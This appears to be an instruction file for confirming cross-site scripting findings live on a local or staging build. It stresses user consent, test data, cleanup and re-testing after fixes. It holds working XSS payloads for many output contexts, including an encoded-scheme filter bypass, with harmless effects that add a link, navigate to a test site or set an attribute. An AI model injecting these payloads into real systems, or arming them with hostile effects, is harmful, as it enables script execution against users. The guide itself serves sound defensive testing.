# Live check

A source review says a path exists. A live check says what the browser did
with it. Use the harmless test codes from
[XSS Playground](https://xss-playground.com) in a local or dev build.

## Before you start

All of these must hold. Otherwise report the finding as "Not verified".

- The target runs locally or on a dev or staging host the user controls, with
  test accounts and test data. Never production, never another party's site.
- The user agreed to a live check on that URL.
- You have a way to load the page and read the DOM (a browser tool, or the
  user doing it and telling you what they see).

## What a test code does and what it reveals

A test code does one thing when it runs: it goes to the XSS Playground arrival
page, or leaves a link to it. It reads no cookies, storage, or input. The
arrival page receives the scenario name, the origin where the code ran, and,
for some scenarios, `worked` or `blocked`. It shows them as text.

Tell the user this before using the `MOVE` effect or opening a `LINK`:

- The browser makes a request to `xss-playground.com`. The site's host sees
  the request like any web request (IP address, user agent, the scenario name
  in the query string).
- The browser sends a `Referer` header. With the default policy that is the
  origin of the page under test, for example `http://localhost:3000/` or
  `https://staging.internal.example/`. A looser `Referrer-Policy` on the target
  sends the full URL.
- The origin is also put after `#` in the address. That part stays in the
  browser and is not sent to the server; the arrival page reads it to show
  where the code ran.

If the user does not want an internal hostname to leave their machine, use the
`LOCAL` effect. It contacts nothing.

## Effects

Replace `{slug}` with the scenario slug. Replace `/en/` with `/ko/`, `/ja/`,
or `/zh/` for an arrival page in that language.

| Name    | What happens when it runs                 | Code                                                                                                                                                                                                                                  |
| ------- | ----------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `LINK`  | Adds a link at the top of the page        | `(function(a){a.href='https://xss-playground.com/en/redirected?from={slug}#at='+encodeURIComponent(location.origin);a.target='_blank';a.textContent='XSS Playground: {slug}';document.body.prepend(a)})(document.createElement('a'))` |
| `MOVE`  | Navigates to the arrival page             | `location.href='https://xss-playground.com/en/redirected?from={slug}#at='+encodeURIComponent(location.origin)`                                                                                                                        |
| `LOCAL` | Sets an attribute on `<html>`, no network | `document.documentElement.setAttribute('data-xss-check','{slug}')`                                                                                                                                                                    |

Prefer `LINK`: the page stays open for inspection and nothing is contacted
until someone clicks the link. `LOCAL` is not an XSS Playground scenario code;
it is the same test with the outside link removed.

## Test code per output context

Replace `{EFFECT}` with one of the effects above. Rows marked "MOVE only" or
"LINK only" exist on XSS Playground with that effect; `LOCAL` works in all of
them.

| Where the input ends up                      | Scenario slug             | Input to submit                                                       | Notes                           |
| -------------------------------------------- | ------------------------- | --------------------------------------------------------------------- | ------------------------------- |
| HTML written by the server or template       | `event-handler-attribute` | `<img src=x onerror="{EFFECT}">`                                      |                                 |
| Same, to test `<script>` handling            | `script-tag-injection`    | `<script>{EFFECT}</script>`                                           | Never runs through `innerHTML`  |
| Same, to test SVG handling                   | `svg-onload`              | `<svg onload="{EFFECT}"></svg>`                                       |                                 |
| `innerHTML`, `v-html`, raw-HTML prop         | `dom-innerhtml-sink`      | `<img src=x onerror="{EFFECT}">`                                      |                                 |
| Quoted attribute value                       | `profile-rendering-xss`   | `" autofocus onfocus="{EFFECT}" x="`                                  | Needs a focusable element       |
| `href` or other URL attribute                | `javascript-url`          | `<a href="javascript:void({EFFECT})">XSS Playground: {slug}</a>`      | MOVE only. Click the link       |
| URL filter that matches the literal scheme   | `encoded-protocol-bypass` | `<a href="jav&#x61;script:void({EFFECT})">XSS Playground: {slug}</a>` | MOVE only. Click the link       |
| String inside a `<script>` block             | `js-context-breakout`     | `";{EFFECT};//`                                                       | Use `'` if the string uses `'`  |
| Value inside a `<style>` block               | `css-context-injection`   | `</style><img src=x onerror="{EFFECT}"><style>`                       |                                 |
| Markdown rendered to HTML                    | `markdown-link-xss`       | `[XSS Playground: {slug}](javascript:void({EFFECT}))`                 | MOVE only. Click the link       |
| Uploaded `.svg` opened from the app's origin | `file-upload-preview-xss` | `<svg xmlns="http://www.w3.org/2000/svg" onload="{EFFECT}"></svg>`    | MOVE only. Save as a file       |
| Stored value shown later on another page     | `blind-xss-workflow`      | `<img src=x onerror="{EFFECT}">`                                      | LINK only. Check the later page |

When the input is only the URL itself (a profile link field, a `next=`
parameter), submit just the `javascript:void(…)` part.

Each scenario has a page with the copyable code, what to expect, and defenses:
`https://xss-playground.com/en/scenarios/{slug}`. Other scenarios there cover
what injected code could do next (for example `beacon-exfil` and `csrf-image`
show whether CSP stops outbound requests) and are not needed to confirm XSS.

## Steps

1. Pick the row that matches the output context you traced. One code per
   candidate; do not try variations until something works.
2. Submit it through the real input: the form field, URL parameter, API call,
   or uploaded file. For stored input, note the record you created.
3. Load the page where the value is rendered, signed in as the affected kind
   of user where that matters. Click the link for click-only rows.
4. Read the result and record the status.
5. Delete the test records you created.

## Reading the result

| What you see                                                                                            | Status           |
| ------------------------------------------------------------------------------------------------------- | ---------------- |
| The "XSS Playground: {slug}" link appeared, the arrival page opened, or `data-xss-check` is on `<html>` | Executed         |
| The code is visible on the page as characters; the DOM has a text node, no new element                  | Rendered as text |
| The element is in the DOM (or was stripped) and nothing ran                                             | Blocked          |
| You could not submit the input, reach the page, or read the DOM                                         | Not verified     |

For "Blocked", say which layer did it:

- The element is there but the `on…` attribute or `javascript:` URL is gone: a
  sanitizer or the framework removed it. That is the control working; move the
  candidate to "Cleared".
- The attribute is still there and the console shows a Content Security Policy
  violation: CSP blocked it. The injection is real; keep the finding.
- The content sits inside a sandboxed `<iframe>`: the sandbox stopped it.
- No reason found: report "Blocked, cause unknown" and what you checked.

"Rendered as text" clears that output context only. If the same value is also
used in another context (an attribute, a URL, a script block), test that one
separately.

## After a fix

Submit the same code again and expect "Rendered as text" or "Blocked" with the
intended layer. Then submit ordinary content (text with `<` and `&`, a normal
`https:` link, the formatting the feature supports) and confirm it still
renders as designed.
